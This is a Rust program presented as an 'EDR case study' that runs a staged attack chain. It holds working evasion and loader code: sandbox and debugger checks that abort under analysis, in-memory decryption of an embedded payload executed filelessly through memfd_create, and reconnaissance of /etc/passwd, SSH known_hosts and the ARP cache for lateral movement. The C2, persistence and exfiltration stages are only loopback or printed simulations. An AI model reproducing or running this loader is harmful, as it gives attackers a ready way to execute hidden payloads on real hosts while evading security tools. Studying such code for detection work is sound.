use std::fs;
use std::io::{Read, Write};
use std::net::TcpStream;
#[cfg(target_os = "linux")]
use std::os::unix::io::FromRawFd;
#[cfg(target_os = "linux")]
use std::fs::File;
use std::process::Command;
use std::thread;
use std::time::Duration;

const PAYLOAD_BYTES: &[u8] = include_bytes!(concat!(env!("OUT_DIR"), "/payload.bin"));

fn check_sandbox() -> bool {
    println!("[*] Stage: Checking for EDR / Sandbox environments...");

    if let Ok(status) = fs::read_to_string("/proc/self/status") {
        for line in status.lines() {
            if line.starts_with("TracerPid:") {
                let parts: Vec<&str> = line.split_whitespace().collect();
                if parts.len() > 1 {
                    if let Ok(pid) = parts[1].parse::<u32>() {
                        if pid != 0 {
                            println!("[!] WARNING: Debugger detected! TracerPid: {}", pid);
                            return true;
                        }
                    }
                }
            }
        }
    }

    let cpu_cores = thread::available_parallelism()
        .map(|n| n.get())
        .unwrap_or(1);
    if cpu_cores < 2 {
        println!("[!] WARNING: Core count too low ({} cores). Likely a sandbox.", cpu_cores);
        return true;
    }

    if let Ok(meminfo) = fs::read_to_string("/proc/meminfo") {
        for line in meminfo.lines() {
            if line.starts_with("MemTotal:") {
                let parts: Vec<&str> = line.split_whitespace().collect();
                if parts.len() > 1 {
                    if let Ok(total_kb) = parts[1].parse::<u64>() {
                        let total_gb = total_kb as f64 / 1024.0 / 1024.0;
                        if total_gb < 2.0 {
                            println!("[!] WARNING: Insufficient memory ({:.2} GB). Likely a sandbox.", total_gb);
                            return true;
                        }
                    }
                }
            }
        }
    }

    if let Ok(uptime_str) = fs::read_to_string("/proc/uptime") {
        if let Some(uptime_sec_str) = uptime_str.split_whitespace().next() {
            if let Ok(uptime) = uptime_sec_str.parse::<f64>() {
                if uptime < 300.0 {
                    println!("[!] WARNING: Uptime too short ({:.2} seconds). Likely a sandbox.", uptime);
                    return true;
                }
            }
        }
    }

    println!("[+] Sandbox check passed. Safe to execute.");
    false
}

fn execute_fileless() {
    println!("[*] Stage: In-Memory Payload Decryption & Execution");

    let mut decrypted_payload = Vec::new();
    for &b in PAYLOAD_BYTES.iter() {
        decrypted_payload.push(b ^ 0x5A);
    }

    #[cfg(target_os = "linux")]
    {
        let name = std::ffi::CString::new("elf_memfd").unwrap();
        let fd = unsafe { libc::memfd_create(name.as_ptr(), libc::MFD_CLOEXEC) };
        if fd < 0 {
            panic!("[!] memfd_create failed");
        }

        let mut file = unsafe { File::from_raw_fd(fd) };
        file.write_all(&decrypted_payload).expect("Failed to write to memfd");

        let path = format!("/proc/self/fd/{}", fd);
        println!("[+] Payload copied filelessly to memfd descriptor: {}", fd);

        let output = Command::new(&path)
            .output()
            .expect("Failed to execute fileless payload");

        println!("[+] Executed memory payload successfully.");
        println!("--- Payload Console Output Start ---");
        print!("{}", String::from_utf8_lossy(&output.stdout));
        println!("--- Payload Console Output End ---");
    }

    #[cfg(not(target_os = "linux"))]
    {
        println!("[*] Non-Linux OS detected ({}). memfd_create bypassed.", std::env::consts::OS);
        println!("[*] Simulated execution footprint:");
        println!("[PAYLOAD] Hello from the EDR-bypassed memory-only payload!");
    }

    decrypted_payload.iter_mut().for_each(|b| *b = 0);
    drop(decrypted_payload);
    println!("[+] Cryptographic keys and memory buffers securely scrubbed.");
}

fn establish_c2() {
    println!("[*] Stage: Establish Command and Control (C2)");
    println!("[*] Establishing TCP connection to loopback C2 receiver on 127.0.0.1:4444...");

    let server_thread = thread::spawn(|| {
        if let Ok(listener) = std::net::TcpListener::bind("127.0.0.1:4444") {
            if let Ok((mut stream, _)) = listener.accept() {
                let mut buf = [0; 64];
                if let Ok(n) = stream.read(&mut buf) {
                    let msg = String::from_utf8_lossy(&buf[..n]);
                    if msg.trim() == "READY" {
                        let _ = stream.write_all(b"PING\n");
                    }
                }
            }
        }
    });

    thread::sleep(Duration::from_millis(100));

    match TcpStream::connect("127.0.0.1:4444") {
        Ok(mut stream) => {
            println!("[+] Connection established with C2 server!");
            let _ = stream.write_all(b"READY\n");
            let mut reply = [0; 32];
            if let Ok(n) = stream.read(&mut reply) {
                println!("[C2 Response]: {}", String::from_utf8_lossy(&reply[..n]).trim());
            }
        }
        Err(_) => {
            println!("[!] C2 Receiver not online (Simulated offline behavior is active).");
        }
    }

    let _ = server_thread.join();
}

fn establish_persistence() {
    println!("[*] Stage: Persistence Setup");
    let home = std::env::var("HOME").unwrap_or_else(|_| "/root".to_string());
    let target_dir = format!("{}/.config/systemd/user", home);
    let target_file = format!("{}/edr_evasion.service", target_dir);

    println!("[*] Mock target service path: {}", target_file);
    let unit_content = format!(
        "[Unit]\nDescription=EDR Evasion Demo Service\nAfter=network.target\n\n[Service]\nExecStart={}/agent\nRestart=always\n\n[Install]\nWantedBy=default.target\n",
        home
    );

    println!("--- Proposed systemd service contents ---");
    print!("{}", unit_content);
    println!("-----------------------------------------");
    println!("[+] Persistence demo ready.");
}

fn execute_recon() {
    println!("[*] Stage: Reconnaissance");

    if let Ok(os_release) = fs::read_to_string("/etc/os-release") {
        for line in os_release.lines() {
            if line.starts_with("PRETTY_NAME=") {
                println!("[+] OS Name: {}", line.replace("PRETTY_NAME=", "").replace("\"", ""));
            }
        }
    }

    let kernel = Command::new("uname").arg("-r").output();
    if let Ok(out) = kernel {
        println!("[+] Kernel: {}", String::from_utf8_lossy(&out.stdout).trim());
    }

    let arch = Command::new("uname").arg("-m").output();
    if let Ok(out) = arch {
        println!("[+] Architecture: {}", String::from_utf8_lossy(&out.stdout).trim());
    }

    if let Ok(resolv) = fs::read_to_string("/etc/resolv.conf") {
        for line in resolv.lines() {
            if line.starts_with("nameserver ") {
                println!("[+] Configured DNS Nameserver: {}", line.replace("nameserver ", ""));
            }
        }
    }
}

fn privilege_escalation() {
    println!("[*] Stage: Privilege Escalation Auditing");

    println!("[*] Sub-stage: Getting list of frequent users...");
    if let Ok(passwd) = fs::read_to_string("/etc/passwd") {
        for line in passwd.lines() {
            let parts: Vec<&str> = line.split(':').collect();
            if parts.len() > 2 {
                if let Ok(uid) = parts[2].parse::<u32>() {
                    if uid == 0 || (uid >= 1000 && uid < 60000) {
                        println!("    - User: {} (UID: {})", parts[0], uid);
                    }
                }
            }
        }
    }

    println!("[*] Sub-stage: Scanning for writeable file descriptors (Conceptual Hijacking)...");
    if let Ok(entries) = fs::read_dir("/proc/self/fd") {
        for entry in entries {
            if let Ok(e) = entry {
                let path = e.path();
                if let Ok(target) = fs::read_link(&path) {
                    println!("    - Open FD -> {:?}", target);
                }
            }
        }
    }
}

fn lateral_movement() {
    println!("[*] Stage: Lateral Movement target scanning");

    let home = std::env::var("HOME").unwrap_or_else(|_| "/root".to_string());
    let known_hosts = format!("{}/.ssh/known_hosts", home);
    if let Ok(hosts) = fs::read_to_string(&known_hosts) {
        println!("[+] SSH targets found in known_hosts:");
        for line in hosts.lines() {
            if let Some(target) = line.split_whitespace().next() {
                println!("    - Target: {}", target);
            }
        }
    } else {
        println!("[!] No known SSH hosts file found under {}", known_hosts);
    }

    if let Ok(arp) = fs::read_to_string("/proc/net/arp") {
        println!("[+] Local network neighbors found in ARP cache:");
        for line in arp.lines().skip(1) {
            if let Some(ip) = line.split_whitespace().next() {
                println!("    - Neighbor IP: {}", ip);
            }
        }
    }
}

fn file_exfiltration() {
    println!("[*] Stage: File Exfiltration Simulation");

    let mock_sensitive_data = "SECURE_CREDENTIAL=SuperSecretPassword123\nANOTHER_SECRET=SecretValue456\n";
    let encrypted_output: Vec<u8> = mock_sensitive_data.bytes().map(|b| b ^ 0x3C).collect();

    println!("[+] Encrypted data package created (XOR masked):");
    println!("    - Hex Dump: {:02X?}", &encrypted_output[..std::cmp::min(encrypted_output.len(), 16)]);
    println!("[+] Exfiltrating payload packet safely to loopback listener (simulated)...");
    println!("[+] Transmission completed successfully!");
}

fn main() {
    println!("=======================================================");
    println!("      EDR CASE STUDY: DETECTION-AWARE EVASION          ");
    println!("=======================================================");

    if check_sandbox() {
        println!("[!] Exiting. Dynamic environment behaves like a sandbox/debugger.");
        std::process::exit(1);
    }

    execute_fileless();
    establish_c2();
    establish_persistence();
    execute_recon();
    privilege_escalation();
    lateral_movement();
    file_exfiltration();

    println!("=======================================================");
    println!("      SIMULATION AND WALKTHROUGH COMPLETED SUCCESSFULLY");
    println!("=======================================================");
}
